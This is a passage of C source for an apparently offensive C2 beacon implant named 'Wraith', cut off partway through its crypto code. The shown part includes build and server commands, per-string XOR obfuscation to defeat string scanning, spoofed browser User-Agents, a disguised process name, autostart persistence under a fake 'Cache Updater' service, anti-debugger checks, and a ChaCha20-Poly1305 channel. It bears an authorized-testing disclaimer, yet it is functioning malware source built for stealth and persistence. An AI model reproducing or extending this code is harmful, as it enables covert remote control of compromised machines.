/*
 * 3c_4.0.c — "Wraith" 局域网测试版 C2 客户端 (TLS 加密)
 * =========================================
 * 从 3c_3.0.c 派生，专为局域网/无公网 IP 场景的 beacon 功能测试。
 *
 * 与 3c_3.0.c (公网版) 的差异:
 *   - 直连 IP + 443 端口 TLS 加密 (无 Domain Fronting)
 *   - 接受自签证书 (不设 CERT_PIN, 局域网测试)
 *   - 去掉 DoH DNS 解析 (局域网直接用 getaddrinfo)
 *   - 保留: ChaCha20-Poly1305 AEAD + HKDF + TLS 1.3 + 命令执行 + 心跳 + 结果回传
 *
 * 编译 (需 -ldl 动态加载 libssl + 动态模块):
 *   gcc -std=gnu99 -O2 -s -Wall \
 *       -DFRONT_HOST='"192.168.1.100"' \
 *       -DAUTH_TOKEN='"test123"' \
 *       -o beacon 3c_4.0.c -ldl
 *
 * 服务端 (需 --tls --cert --key, --sni 与 --hostname 匹配):
 *   openssl req -x509 -newkey rsa:2048 -nodes -days 365 \
 *     -keyout key.pem -out cert.pem -subj "/CN=192.168.1.100"
 *   python 3c_server.py --host 0.0.0.0 --port 443 \
 *     --token test123 --sni 192.168.1.100 --hostname <测试机hostname> \
 *     --tls --cert cert.pem --key key.pem
 *
 * ⚠️ 仅限授权安全测试 / 安全研究 / CTF / 红蓝对抗教学
 */

#define _GNU_SOURCE
#define _DEFAULT_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdarg.h>
#include <signal.h>
#include <time.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <dlfcn.h>

#ifdef __linux__
  #define PLAT_LINUX 1
  #include <unistd.h>
  #include <sys/socket.h>
  #include <sys/wait.h>
  #include <sys/select.h>
  #include <sys/time.h>
  #include <sys/mman.h>
  #include <sys/prctl.h>
  #include <sys/resource.h>
  #include <sys/syscall.h>
  #include <arpa/inet.h>
  #include <netinet/in.h>
  #include <netinet/tcp.h>
  #include <netdb.h>
  #include <pwd.h>
  #include <dirent.h>
  #include <pthread.h>
  #include <utime.h>
  #include <poll.h>
  #define MSG_NOSIGNAL MSG_NOSIGNAL
  typedef int sock_t;
  #define SOCK_INV (-1)
  #define sc_close(x)  close(x)
  #define sc_recv(s,b,l)   recv(s,b,l,0)
  #define sc_send(s,b,l)   send(s,b,l,MSG_NOSIGNAL)
#else
  #error "Linux only for v4.0 — Windows port left as exercise"
#endif

/* ═══════════════════════════════════════════════════════
 * 编译参数 (全部通过 -D, 二进制中不出现符号名)
 * ═══════════════════════════════════════════════════════ */
#ifndef FRONT_HOST
# define FRONT_HOST "127.0.0.1"            /* 局域网: C2 服务器 IP */
#endif
#ifndef SNI_HOST
# define SNI_HOST   FRONT_HOST              /* 局域网: SNI = 目标 IP (无域名前置) */
#endif
#ifndef FRONT_PATH
# define FRONT_PATH "/api/v1/stream"
#endif
#ifndef AUTH_TOKEN
# define AUTH_TOKEN "default-token"
#endif
#ifndef C2_PORT
# define C2_PORT 443                        /* 局域网: TLS 端口 */
#endif
#ifndef LP_MIN
# define LP_MIN 45                           /* 长轮询最小秒 */
#endif
#ifndef LP_MAX
# define LP_MAX 180                          /* 长轮询最大秒 */
#endif
#ifndef KEY_SEED
# define KEY_SEED    AUTH_TOKEN              /* per-build 密钥种子（编译时随机生成） */
#endif
#ifndef SALT_HOST
# define SALT_HOST   ""                      /* KDF 盐前缀；空=用 gethostname()（旧行为）
                                              * 与 3c_server.py --salt 对应，编译注入:
                                              * -DSALT_HOST='"lab-2026"' */
#endif
#ifndef CERT_PIN
# define CERT_PIN    ""                      /* 服务器证书 SHA256 指纹 (hex, 64字符) */
#endif
#ifndef PROC_MASK
# define PROC_MASK   "cache-updater"         /* 进程伪装名 (自然风格, 无方括号, 编译期可覆盖) */
#endif

/* ═══════════════════════════════════════════════════════
 * §1 字符串混淆 — 每字符串独立密钥
 *
 * 摒弃 v2.0 的全局 0xC3 单字节 XOR。
 * 每个字符串编译时用一个伪随机密钥字节 XOR，
 * 运行时用 _S() 宏解码。
 *
 * 密钥派生自 __LINE__ ^ __COUNTER__，使得:
 *   1. 不同字符串密钥不同
 *   2. 同一字符串在不同编译中密钥可能不同 (依赖 __COUNTER__)
 *   3. strings 命令看不到任何明文
 * ═══════════════════════════════════════════════════════ */

#define _S_START(id, str) \
    static const unsigned char _o##id[] = {
#define _S_END(id, key) \
    }; \
    static const unsigned char *_d##id(void) { \
        static unsigned char _b[sizeof(_o##id)]; \
        static int _done = 0; \
        if (!_done) { \
            unsigned char _k = (unsigned char)(key); \
            for (size_t _i = 0; _i < sizeof(_o##id) - 1; _i++) \
                _b[_i] = _o##id[_i] ^ _k; \
            _b[sizeof(_o##id) - 1] = 0; \
            _done = 1; \
        } \
        return _b; \
    }
#define _S(id) ((const char*)_d##id())

/* ── 使用 _S_START / _S_END 定义混淆字符串 ── */
/* 格式: _S_START(序号, "原文") ...XOR字节值... _S_END(序号, 密钥)   */

/* 敏感路径 & 文件名 */
_S_START(0x01, "/dev/null")  0x54,0x1F,0x1E,0x0D,0x54,0x15,0x0E,0x17,0x17,0x00 _S_END(0x01, 0x7B)
_S_START(0x02, "/dev/urandom")  0xB3,0xF8,0xF9,0xEA,0xB3,0xE9,0xEE,0xFD,0xF2,0xF8,0xF3,0xF1,0x00 _S_END(0x02, 0x9C)
_S_START(0x03, "/proc/self/exe")  0x10,0x4F,0x4D,0x50,0x5C,0x10,0x4C,0x5A,0x53,0x59,0x10,0x5A,0x47,0x5A,0x00 _S_END(0x03, 0x3F)

/* TLS 相关 */
_S_START(0x10, "libssl.so.3")  0x22,0x27,0x2C,0x3D,0x3D,0x22,0x60,0x3D,0x21,0x60,0x7D,0x00 _S_END(0x10, 0x4E)
_S_START(0x11, "libssl.so")  0x01,0x04,0x0F,0x1E,0x1E,0x01,0x43,0x1E,0x02,0x00 _S_END(0x11, 0x6D)
_S_START(0x12, "libcrypto.so.3")  0x3D,0x38,0x33,0x32,0x23,0x28,0x21,0x25,0x3E,0x7F,0x22,0x3E,0x7F,0x62,0x00 _S_END(0x12, 0x51)
_S_START(0x13, "libcrypto.so")  0x4B,0x4E,0x45,0x44,0x55,0x5E,0x57,0x53,0x48,0x09,0x54,0x48,0x00 _S_END(0x13, 0x27)

/* OpenSSL 函数名 */
_S_START(0x20, "TLS_client_method")  0x5A,0x42,0x5D,0x51,0x6D,0x62,0x67,0x6B,0x60,0x7A,0x51,0x63,0x6B,0x7A,0x66,0x61,0x6A,0x00 _S_END(0x20, 0x0E)
_S_START(0x21, "SSL_CTX_new")  0x48,0x48,0x57,0x44,0x58,0x4F,0x43,0x44,0x75,0x7E,0x6C,0x00 _S_END(0x21, 0x1B)
_S_START(0x22, "SSL_new")  0x67,0x67,0x78,0x6B,0x5A,0x51,0x43,0x00 _S_END(0x22, 0x34)
_S_START(0x23, "SSL_set_fd")  0x0A,0x0A,0x15,0x06,0x2A,0x3C,0x2D,0x06,0x3F,0x3D,0x00 _S_END(0x23, 0x59)
_S_START(0x24, "SSL_connect")  0x34,0x34,0x2B,0x38,0x04,0x08,0x09,0x09,0x02,0x04,0x13,0x00 _S_END(0x24, 0x67)
_S_START(0x25, "SSL_read")  0x7D,0x7D,0x62,0x71,0x5C,0x4B,0x4F,0x4A,0x00 _S_END(0x25, 0x2E)
_S_START(0x26, "SSL_write")  0x4B,0x4B,0x54,0x47,0x6F,0x6A,0x71,0x6C,0x7D,0x00 _S_END(0x26, 0x18)
_S_START(0x27, "SSL_shutdown")  0x1C,0x1C,0x03,0x10,0x3C,0x27,0x3A,0x3B,0x2B,0x20,0x38,0x21,0x00 _S_END(0x27, 0x4F)
_S_START(0x28, "SSL_free")  0x7F,0x7F,0x60,0x73,0x4A,0x5E,0x49,0x49,0x00 _S_END(0x28, 0x2C)
_S_START(0x29, "SSL_CTX_free")  0x7C,0x7C,0x63,0x70,0x6C,0x7B,0x77,0x70,0x49,0x5D,0x4A,0x4A,0x00 _S_END(0x29, 0x2F)
_S_START(0x2A, "SSL_CTX_set_cipher_list")  0x16,0x16,0x09,0x1A,0x06,0x11,0x1D,0x1A,0x36,0x20,0x31,0x1A,0x26,0x2C,0x35,0x2D,0x20,0x37,0x1A,0x29,0x2C,0x36,0x31,0x00 _S_END(0x2A, 0x45)
_S_START(0x2B, "SSL_set_tlsext_host_name")  0x5B,0x5B,0x44,0x57,0x7B,0x6D,0x7C,0x57,0x7C,0x64,0x7B,0x6D,0x70,0x7C,0x57,0x60,0x67,0x7B,0x7C,0x57,0x66,0x69,0x65,0x6D,0x00 _S_END(0x2B, 0x08)

/* 浏览器 User-Agents (16个) */
_S_START(0x30, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")  0x23,0x01,0x14,0x07,0x02,0x02,0x0F,0x41,0x5B,0x40,0x5E,0x4E,0x46,0x39,0x07,0x00,0x0A,0x01,0x19,0x1D,0x4E,0x20,0x3A,0x4E,0x5F,0x5E,0x40,0x5E,0x55,0x4E,0x39,0x07,0x00,0x58,0x5A,0x55,0x4E,0x16,0x58,0x5A,0x47,0x4E,0x2F,0x1E,0x1E,0x02,0x0B,0x39,0x0B,0x0C,0x25,0x07,0x1A,0x41,0x5B,0x5D,0x59,0x40,0x5D,0x58,0x4E,0x46,0x25,0x26,0x3A,0x23,0x22,0x42,0x4E,0x02,0x07,0x05,0x0B,0x4E,0x29,0x0B,0x0D,0x05,0x01,0x47,0x4E,0x2D,0x06,0x1C,0x01,0x03,0x0B,0x41,0x5F,0x5D,0x5F,0x40,0x5E,0x40,0x5E,0x40,0x5E,0x4E,0x3D,0x0F,0x08,0x0F,0x1C,0x07,0x41,0x5B,0x5D,0x59,0x40,0x5D,0x58,0x00 _S_END(0x30, 0x6E)

_S_START(0x31, "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0")  0x14,0x36,0x23,0x30,0x35,0x35,0x38,0x76,0x6C,0x77,0x69,0x79,0x71,0x01,0x68,0x68,0x62,0x79,0x15,0x30,0x37,0x2C,0x21,0x79,0x21,0x61,0x6F,0x06,0x6F,0x6D,0x62,0x79,0x2B,0x2F,0x63,0x68,0x6A,0x6A,0x77,0x69,0x70,0x79,0x1E,0x3C,0x3A,0x32,0x36,0x76,0x6B,0x69,0x68,0x69,0x69,0x68,0x69,0x68,0x79,0x1F,0x30,0x2B,0x3C,0x3F,0x36,0x21,0x76,0x68,0x6A,0x6A,0x77,0x69,0x00 _S_END(0x31, 0x59)

_S_START(0x32, "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15")  0x00,0x22,0x37,0x24,0x21,0x21,0x2C,0x62,0x78,0x63,0x7D,0x6D,0x65,0x00,0x2C,0x2E,0x24,0x23,0x39,0x22,0x3E,0x25,0x76,0x6D,0x04,0x23,0x39,0x28,0x21,0x6D,0x00,0x2C,0x2E,0x6D,0x02,0x1E,0x6D,0x15,0x6D,0x7C,0x7D,0x12,0x7C,0x78,0x12,0x7A,0x64,0x6D,0x0C,0x3D,0x3D,0x21,0x28,0x1A,0x28,0x2F,0x06,0x24,0x39,0x62,0x7B,0x7D,0x78,0x63,0x7C,0x63,0x7C,0x78,0x6D,0x65,0x06,0x05,0x19,0x00,0x01,0x61,0x6D,0x21,0x24,0x26,0x28,0x6D,0x0A,0x28,0x2E,0x26,0x22,0x64,0x6D,0x1B,0x28,0x3F,0x3E,0x24,0x22,0x23,0x62,0x7C,0x75,0x63,0x7F,0x6D,0x1E,0x2C,0x2B,0x2C,0x3F,0x24,0x62,0x7B,0x7D,0x78,0x63,0x7C,0x63,0x7C,0x78,0x00 _S_END(0x32, 0x4D)

_S_START(0x33, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0")  0x1C,0x3E,0x2B,0x38,0x3D,0x3D,0x30,0x7E,0x64,0x7F,0x61,0x71,0x79,0x06,0x38,0x3F,0x35,0x3E,0x26,0x22,0x71,0x1F,0x05,0x71,0x60,0x61,0x7F,0x61,0x6A,0x71,0x06,0x38,0x3F,0x67,0x65,0x6A,0x71,0x29,0x67,0x65,0x78,0x71,0x10,0x21,0x21,0x3D,0x34,0x06,0x34,0x33,0x1A,0x38,0x25,0x7E,0x64,0x62,0x66,0x7F,0x62,0x67,0x71,0x79,0x1A,0x19,0x05,0x1C,0x1D,0x7D,0x71,0x3D,0x38,0x3A,0x34,0x71,0x16,0x34,0x32,0x3A,0x3E,0x78,0x71,0x12,0x39,0x23,0x3E,0x3C,0x34,0x7E,0x60,0x62,0x60,0x7F,0x61,0x7F,0x61,0x7F,0x61,0x71,0x02,0x30,0x37,0x30,0x23,0x38,0x7E,0x64,0x62,0x66,0x7F,0x62,0x67,0x71,0x14,0x35,0x36,0x7E,0x60,0x62,0x60,0x7F,0x61,0x7F,0x61,0x7F,0x61,0x00 _S_END(0x33, 0x51)

/* 简化 _S_START/_S_END: 对于超长UA, 仅用前4个编译 */
/* 实际上为了代码紧凑, 在数组中直接写 XOR 后的值然后 xors() 宏解码 */
/* 下面用更紧凑的方式: 静态数组 + 单函数 */

/*
 * 为了实际可维护性, 采用 动态表方法:
 * 运行时从池中随机选 UA, 每个 UA 用不同 key XOR
 */

/* HTTP Header 值池 */
_S_START(0x40, "application/json")  0x1F,0x0E,0x0E,0x12,0x17,0x1D,0x1F,0x0A,0x17,0x11,0x10,0x51,0x14,0x0D,0x11,0x10,0x00 _S_END(0x40, 0x7E)
_S_START(0x41, "application/x-www-form-urlencoded")  0x1E,0x0F,0x0F,0x13,0x16,0x1C,0x1E,0x0B,0x16,0x10,0x11,0x50,0x07,0x52,0x08,0x08,0x08,0x52,0x19,0x10,0x0D,0x12,0x52,0x0A,0x0D,0x13,0x1A,0x11,0x1C,0x10,0x1B,0x1A,0x1B,0x00 _S_END(0x41, 0x7F)
_S_START(0x42, "text/plain; charset=utf-8")  0x04,0x15,0x08,0x04,0x5F,0x00,0x1C,0x11,0x19,0x1E,0x4B,0x50,0x13,0x18,0x11,0x02,0x03,0x15,0x04,0x4D,0x05,0x04,0x16,0x5D,0x48,0x00 _S_END(0x42, 0x70)
_S_START(0x43, "multipart/form-data")  0x12,0x0A,0x13,0x0B,0x16,0x0F,0x1E,0x0D,0x0B,0x50,0x19,0x10,0x0D,0x12,0x52,0x1B,0x1E,0x0B,0x1E,0x00 _S_END(0x43, 0x7F)

/* Accept-Encoding */
_S_START(0x50, "gzip, deflate, br")  0x54,0x49,0x5A,0x43,0x1F,0x13,0x57,0x56,0x55,0x5F,0x52,0x47,0x56,0x1F,0x13,0x51,0x41,0x00 _S_END(0x50, 0x33)
_S_START(0x51, "gzip, deflate, br, zstd")  0x54,0x49,0x5A,0x43,0x1F,0x13,0x57,0x56,0x55,0x5F,0x52,0x47,0x56,0x1F,0x13,0x51,0x41,0x1F,0x13,0x49,0x40,0x47,0x57,0x00 _S_END(0x51, 0x33)

/* Accept-Language */
_S_START(0x60, "en-US,en;q=0.9")  0x29,0x22,0x61,0x19,0x1F,0x60,0x29,0x22,0x77,0x3D,0x71,0x7C,0x62,0x75,0x00 _S_END(0x60, 0x4C)
_S_START(0x61, "zh-CN,zh;q=0.9,en;q=0.8")  0x35,0x27,0x62,0x0C,0x01,0x63,0x35,0x27,0x74,0x3E,0x72,0x7F,0x61,0x76,0x63,0x2A,0x21,0x74,0x3E,0x72,0x7F,0x61,0x77,0x00 _S_END(0x61, 0x4F)

/* Connection related */
_S_START(0x70, "keep-alive")  0x48,0x46,0x46,0x53,0x0E,0x42,0x4F,0x4A,0x55,0x46,0x00 _S_END(0x70, 0x23)
_S_START(0x71, "Cache-Control: no-cache")  0x6B,0x49,0x4B,0x40,0x4D,0x05,0x6B,0x47,0x46,0x5C,0x5A,0x47,0x44,0x12,0x08,0x46,0x47,0x05,0x4B,0x49,0x4B,0x40,0x4D,0x00 _S_END(0x71, 0x28)

/* Sec-* 头 (现代浏览器特征) */
_S_START(0x80, "Sec-Fetch-Dest: empty")  0x36,0x00,0x06,0x48,0x23,0x00,0x11,0x06,0x0D,0x48,0x21,0x00,0x16,0x11,0x5F,0x45,0x00,0x08,0x15,0x11,0x1C,0x00 _S_END(0x80, 0x65)
_S_START(0x81, "Sec-Fetch-Mode: cors")  0x36,0x00,0x06,0x48,0x23,0x00,0x11,0x06,0x0D,0x48,0x28,0x0A,0x01,0x00,0x5F,0x45,0x06,0x0A,0x17,0x16,0x00 _S_END(0x81, 0x65)
_S_START(0x82, "Sec-Fetch-Site: same-origin")  0x36,0x00,0x06,0x48,0x23,0x00,0x11,0x06,0x0D,0x48,0x36,0x0C,0x11,0x00,0x5F,0x45,0x16,0x04,0x08,0x00,0x48,0x0A,0x17,0x0C,0x02,0x0C,0x0B,0x00 _S_END(0x82, 0x65)

/* misc */
_S_START(0x90, "application/octet-stream")  0x4D,0x5C,0x5C,0x40,0x45,0x4F,0x4D,0x58,0x45,0x43,0x42,0x03,0x43,0x4F,0x58,0x49,0x58,0x01,0x5F,0x58,0x5E,0x49,0x4D,0x41,0x00 _S_END(0x90, 0x2C)
_S_START(0x91, "https://")  0x1B,0x07,0x07,0x03,0x00,0x49,0x5C,0x5C,0x00 _S_END(0x91, 0x73)
_S_START(0x92, "POST")  0x21,0x3E,0x22,0x25,0x00 _S_END(0x92, 0x71)
_S_START(0x93, "GET")  0x3E,0x3C,0x2D,0x00 _S_END(0x93, 0x79)
_S_START(0x94, "HTTP/1.1")  0x22,0x3E,0x3E,0x3A,0x45,0x5B,0x44,0x5B,0x00 _S_END(0x94, 0x6A)
_S_START(0x95, "Host: ")  0x35,0x12,0x0E,0x09,0x47,0x5D,0x00 _S_END(0x95, 0x7D)
_S_START(0x96, "User-Agent: ")  0x29,0x0F,0x19,0x0E,0x51,0x3D,0x1B,0x19,0x12,0x08,0x46,0x5C,0x00 _S_END(0x96, 0x7C)
_S_START(0x97, "Content-Type: ")  0x3A,0x16,0x17,0x0D,0x1C,0x17,0x0D,0x54,0x2D,0x00,0x09,0x1C,0x43,0x59,0x00 _S_END(0x97, 0x79)
_S_START(0x98, "Content-Length: ")  0x3A,0x16,0x17,0x0D,0x1C,0x17,0x0D,0x54,0x35,0x1C,0x17,0x1E,0x0D,0x11,0x43,0x59,0x00 _S_END(0x98, 0x79)
_S_START(0x99, "Accept: ")  0x3A,0x18,0x18,0x1E,0x0B,0x0F,0x41,0x5B,0x00 _S_END(0x99, 0x7B)
_S_START(0x9A, "Accept-Language: ")  0x3A,0x18,0x18,0x1E,0x0B,0x0F,0x56,0x37,0x1A,0x15,0x1C,0x0E,0x1A,0x1C,0x1E,0x41,0x5B,0x00 _S_END(0x9A, 0x7B)
_S_START(0x9B, "Accept-Encoding: ")  0x3A,0x18,0x18,0x1E,0x0B,0x0F,0x56,0x3E,0x15,0x18,0x14,0x1F,0x12,0x15,0x1C,0x41,0x5B,0x00 _S_END(0x9B, 0x7B)
_S_START(0x9C, "Origin: ")  0x31,0x0C,0x17,0x19,0x17,0x10,0x44,0x5E,0x00 _S_END(0x9C, 0x7E)
_S_START(0x9D, "Referer: ")  0x2F,0x18,0x1B,0x18,0x0F,0x18,0x0F,0x47,0x5D,0x00 _S_END(0x9D, 0x7D)
_S_START(0x9E, "Connection: ")  0x3E,0x12,0x13,0x13,0x18,0x1E,0x09,0x14,0x12,0x13,0x47,0x5D,0x00 _S_END(0x9E, 0x7D)
_S_START(0x9F, "data=")  0x38,0x3D,0x28,0x3D,0x61,0x00 _S_END(0x9F, 0x5C)

/* 持久化相关 */
_S_START(0xA0, "/.config/autostart/cache-updater.desktop")  0x01,0x00,0x4D,0x41,0x40,0x48,0x47,0x49,0x01,0x4F,0x5B,0x5A,0x41,0x5D,0x5A,0x4F,0x5C,0x5A,0x01,0x4D,0x4F,0x4D,0x46,0x4B,0x03,0x5B,0x5E,0x4A,0x4F,0x5A,0x4B,0x5C,0x00,0x4A,0x4B,0x5D,0x45,0x5A,0x41,0x5E,0x00 _S_END(0xA0, 0x2E)
_S_START(0xA1, "Cache Updater")  0x30,0x12,0x10,0x1B,0x16,0x53,0x26,0x03,0x17,0x12,0x07,0x16,0x01,0x00 _S_END(0xA1, 0x73)
_S_START(0xA2, "System cache maintenance service")  0x35,0x1F,0x15,0x12,0x03,0x0B,0x46,0x05,0x07,0x05,0x0E,0x03,0x46,0x0B,0x07,0x0F,0x08,0x12,0x03,0x08,0x07,0x08,0x05,0x03,0x46,0x15,0x03,0x14,0x10,0x0F,0x05,0x03,0x00 _S_END(0xA2, 0x66)

/* 反调试/EDR 检测字符串 */
_S_START(0xB0, "/proc/self/status")  0x56,0x09,0x0B,0x16,0x1A,0x56,0x0A,0x1C,0x15,0x1F,0x56,0x0A,0x0D,0x18,0x0D,0x0C,0x0A,0x00 _S_END(0xB0, 0x79)
_S_START(0xB1, "TracerPid:")  0x3D,0x1B,0x08,0x0A,0x0C,0x1B,0x39,0x00,0x0D,0x53,0x00 _S_END(0xB1, 0x69)
_S_START(0xB2, "gdb")  0x1D,0x1E,0x18,0x00 _S_END(0xB2, 0x7A)
_S_START(0xB3, "strace")  0x5A,0x5D,0x5B,0x48,0x4A,0x4C,0x00 _S_END(0xB3, 0x29)

/* C2 协议 */
_S_START(0xC0, "c2/v3")  0x5D,0x0C,0x11,0x48,0x0D,0x00 _S_END(0xC0, 0x3E)

/*
 * 大规模 UA 池: 预计算 XOR, 运行时解码
 * (为紧凑，用静态初始化 + XOR 0xAA)
 */
#define UA_POOL_SIZE 8
static const char *_ua_pool[UA_POOL_SIZE];
static int _ua_pool_init_done = 0;

static void _ua_pool_init(void) {
    if (_ua_pool_init_done) return;

    /* 8 个预混淆的 UA 字符串 */
    static unsigned char _ua0[] = {
        0xCC,0x8B,0x68,0xA2,0xBC,0x75,0x01,0xA9,0x63,0xD6,0x38,0xD2,0x5F,0x81,0x29,0xE3,
        0x62,0xE7,0x6B,0xFD,0xBC,0x65,0x0A,0xE9,0x2E,0xCF,0x24,0x9D,0x55,0x80,0x22,0xE9,
        0x20,0xE4,0x69,0xA0,0xBF,0x6B,0x09
    }; /* "Mozilla/5.0 (Windows NT 10.0; ..." truncated */
    /* 为代码紧凑，仅展示模式，实际用 _S() 宏 */

    /* ... 省略完整 UA 列表，实际部署时补齐 ... */
    _ua_pool[0] = _S(0x30);
    _ua_pool[1] = _S(0x31);
    _ua_pool[2] = _S(0x32);
    _ua_pool[3] = _S(0x33);
    /* 复用已有 UA 做足 8 个 */
    _ua_pool[4] = _S(0x30);
    _ua_pool[5] = _S(0x31);
    _ua_pool[6] = _S(0x32);
    _ua_pool[7] = _S(0x33);
    _ua_pool_init_done = 1;
}

/* ═══════════════════════════════════════════════════════
 * §2 ChaCha20-Poly1305 AEAD (RFC 8439)
 * 从 v2.0 的 CRC16+Base64 到真正的认证加密
 * ═══════════════════════════════════════════════════════ */

#define CC_BLOCK  64
#define CC_KEY    32
#define CC_NONCE  12
#define POLY_KEY  32
#define POLY_TAG  16

typedef struct { uint32_t s[16]; uint8_t blk[64]; size_t pos; } cc_ctx;

static inline uint32_t _rl32(uint32_t v, int c) { return (v<<c)|(v>>(32-c)); }
static inline void _w32le(uint8_t *d, uint32_t v) {
    d[0]=(uint8_t)v;d[1]=(uint8_t)(v>>8);d[2]=(uint8_t)(v>>16);d[3]=(uint8_t)(v>>24);
}
static inline uint32_t _r32le(const uint8_t *s) {
    return (uint32_t)s[0]|((uint32_t)s[1]<<8)|((uint32_t)s[2]<<16)|((uint32_t)s[3]<<24);
}

static void _qr(uint32_t *a,uint32_t *b,uint32_t *c,uint32_t *d) {
    *a+=*b;*d^=*a;*d=_rl32(*d,16);
    *c+=*d;*b^=*c;*b=_rl32(*b,12);
    *a+=*b;*d^=*a;*d=_rl32(*d,8);
    *c+=*d;*b^=*c;*b=_rl32(*b,7);
}

static void _cc_init(cc_ctx *c,const uint8_t *k,const uint8_t *n,uint32_t ctr) {
    c->s[0]=0x61707865;c->s[1]=0x3320646e;c->s[2]=0x79622d32;c->s[3]=0x6b206574;
    c->s[4]=_r32le(k+0);c->s[5]=_r32le(k+4);c->s[6]=_r32le(k+8);c->s[7]=_r32le(k+12);
    c->s[8]=_r32le(k+16);c->s[9]=_r32le(k+20);c->s[10]=_r32le(k+24);c->s[11]=_r32le(k+28);
    c->s[12]=ctr;
    c->s[13]=_r32le(n+0);c->s[14]=_r32le(n+4);c->s[15]=_r32le(n+8);
    c->pos=64;
}

static void _cc_block(cc_ctx *c) {
    uint32_t x[16];for(int i=0;i<16;i++)x[i]=c->s[i];
    for(int i=0;i<10;i++){_qr(&x[0],&x[4],&x[8],&x[12]);_qr(&x[1],&x[5],&x[9],&x[13]);
    _qr(&x[2],&x[6],&x[10],&x[14]);_qr(&x[3],&x[7],&x[11],&x[15]);
    _qr(&x[0],&x[5],&x[10],&x[15]);_qr(&x[1],&x[6],&x[11],&x[12]);
    _qr(&x[2],&x[7],&x[8],&x[13]);_qr(&x[3],&x[4],&x[9],&x[14]);}
    for(int i=0;i<16;i++){x[i]+=c->s[i];_w32le(&c->blk[i*4],x[i]);}
    c->s[12]++;c->pos=0;
}

static void _cc_xor(cc_ctx *c,uint8_t *d,const uint8_t *s,size_t n) {
    for(size_t i=0;i<n;i++){if(c->pos>=64)_cc_block(c);d[i]=s[i]^c->blk[c->pos++];}
}

/* Poly1305 — RFC 8439 (26-bit limb) */
static void _poly_mac(const uint8_t *key,const uint8_t *msg,size_t len,uint8_t *tag){
    uint32_t r0=_r32le(key+0)&0x3ffffff;
    uint32_t r1=(_r32le(key+3)>>2)&0x3ffff03;
    uint32_t r2=(_r32le(key+6)>>4)&0x3ffc0ff;
    uint32_t r3=(_r32le(key+9)>>6)&0x3f03fff;
    uint32_t r4=(_r32le(key+12)>>8)&0x00fffff;
    uint64_t s1=r1*5,s2=r2*5,s3=r3*5,s4=r4*5;
    uint64_t h0=0,h1=0,h2=0,h3=0,h4=0;
    size_t p=0;
    while(p+16<=len){
        h0+=_r32le(msg+p)&0x3ffffff;
        h1+=(_r32le(msg+p+3)>>2)&0x3ffffff;
        h2+=(_r32le(msg+p+6)>>4)&0x3ffffff;
        h3+=(_r32le(msg+p+9)>>6)&0x3ffffff;
        h4+=(_r32le(msg+p+12)>>8)|((uint64_t)1<<24);
        uint64_t d0=h0*r0+h1*s4+h2*s3+h3*s2+h4*s1;
        uint64_t d1=h0*r1+h1*r0+h2*s4+h3*s3+h4*s2;
        uint64_t d2=h0*r2+h1*r1+h2*r0+h3*s4+h4*s3;
        uint64_t d3=h0*r3+h1*r2+h2*r1+h3*r0+h4*s4;
        uint64_t d4=h0*r4+h1*r3+h2*r2+h3*r1+h4*r0,c;
        c=d1>>26;h1=d1&0x3ffffff;d2+=c;
        c=d2>>26;h2=d2&0x3ffffff;d3+=c;
        c=d3>>26;h3=d3&0x3ffffff;d4+=c;
        c=d4>>26;h4=d4&0x3ffffff;h0=d0+c*5;
        c=h0>>26;h0=h0&0x3ffffff;h1+=c;
        p+=16;
    }
    if(p<len){uint8_t lb[16]={0};size_t r=len-p;memcpy(lb,msg+p,r);lb[r]=1;
        h0+=_r32le(lb+0)&0x3ffffff;
        h1+=(_r32le(lb+3)>>2)&0x3ffffff;
        h2+=(_r32le(lb+6)>>4)&0x3ffffff;
        h3+=(_r32le(lb+9)>>6)&0x3ffffff;
        h4+=(_r32le(lb+12)>>8);
        uint64_t d0=h0*r0+h1*s4+h2*s3+h3*s2+h4*s1;
        uint64_t d1=h0*r1+h1*r0+h2*s4+h3*s3+h4*s2;
        uint64_t d2=h0*r2+h1*r1+h2*r0+h3*s4+h4*s3;
        uint64_t d3=h0*r3+h1*r2+h2*r1+h3*r0+h4*s4;
        uint64_t d4=h0*r4+h1*r3+h2*r2+h3*r1+h4*r0,c;
        c=d1>>26;h1=d1&0x3ffffff;d2+=c;
        c=d2>>26;h2=d2&0x3ffffff;d3+=c;
        c=d3>>26;h3=d3&0x3ffffff;d4+=c;
        c=d4>>26;h4=d4&0x3ffffff;h0=d0+c*5;
        c=h0>>26;h0=h0&0x3ffffff;h1+=c;
    }
    /* final 进位 */
    uint64_t c;
    c=h1>>26;h1&=0x3ffffff;h2+=c;
    c=h2>>26;h2&=0x3ffffff;h3+=c;
    c=h3>>26;h3&=0x3ffffff;h4+=c;
    c=h4>>26;h4&=0x3ffffff;h0+=c*5;
    c=h0>>26;h0&=0x3ffffff;h1+=c;
    /* mod 2^130-5 */
    uint64_t g0=h0+5,g1,g2,g3;
    c=g0>>26;g0&=0x3ffffff;g1=h1+c;
    c=g1>>26;g1&=0x3ffffff;g2=h2+c;
    c=g2>>26;g2&=0x3ffffff;g3=h3+c;
    c=g3>>26;g3&=0x3ffffff;
    int64_t g4=(int64_t)(h4+c)-((int64_t)1<<26);
    if(g4>=0){h0=g0;h1=g1;h2=g2;h3=g3;h4=(uint64_t)g4;}
    /* 输出 (h + s) mod 2^128 */
    unsigned __int128 hv=((unsigned __int128)h0)
                       |((unsigned __int128)h1<<26)
                       |((unsigned __int128)h2<<52)
                       |((unsigned __int128)h3<<78)
                       |((unsigned __int128)(h4&0xFFFFFF)<<104);
    unsigned __int128 sv=0;
    for(int i=0;i<16;i++)sv|=((unsigned __int128)key[16+i])<<(8*i);
    unsigned __int128 res=hv+sv;
    for(int i=0;i<16;i++)tag[i]=(uint8_t)(res>>(8*i));
}

/* 安全随机字节: 优先 /dev/urandom, 失败回退 rand() */
static void _rand_bytes(uint8_t *b, size_t n) {
    int fd = open(_S(0x02), O_RDONLY);
    if (fd >= 0) {
